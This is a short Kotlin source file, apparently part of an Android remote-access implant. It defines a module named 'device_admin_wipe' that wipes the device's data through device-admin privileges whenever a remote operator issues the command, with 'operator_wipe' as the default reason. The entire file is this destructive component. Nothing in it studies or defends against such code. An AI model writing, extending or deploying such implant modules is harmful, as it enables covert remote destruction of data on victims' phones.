package com.platform.agent.modules

import android.content.Context
import com.platform.agent.oem.DeviceAdminHelper
import org.json.JSONObject

object DeviceAdminWipeModule : ImplantModule {
    override val commandName = "device_admin_wipe"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val reason = params.optString("reason", "operator_wipe")
        return DeviceAdminHelper.wipeData(context, reason)
    }
}
